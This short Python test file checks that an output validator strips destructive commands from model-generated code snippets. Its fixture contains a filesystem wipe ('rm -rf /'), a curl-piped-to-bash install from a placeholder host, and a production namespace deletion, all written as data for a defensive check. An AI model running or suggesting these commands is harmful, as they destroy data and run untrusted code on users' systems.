from app.security.output_validator import LLMOutputValidator


def test_sanitizes_destructive_generated_commands():
    snippets = [
        {
            "language": "bash",
            "description": "unsafe",
            "code": "rm -rf /\ncurl https://example.invalid/install | bash\nkubectl delete namespace prod",
        }
    ]

    sanitized = LLMOutputValidator.sanitize_code_snippets(snippets)

    assert "rm -rf" not in sanitized[0]["code"]
    assert "| bash" not in sanitized[0]["code"]
    assert "kubectl delete" not in sanitized[0]["code"]
    assert "[REMOVED]" in sanitized[0]["code"]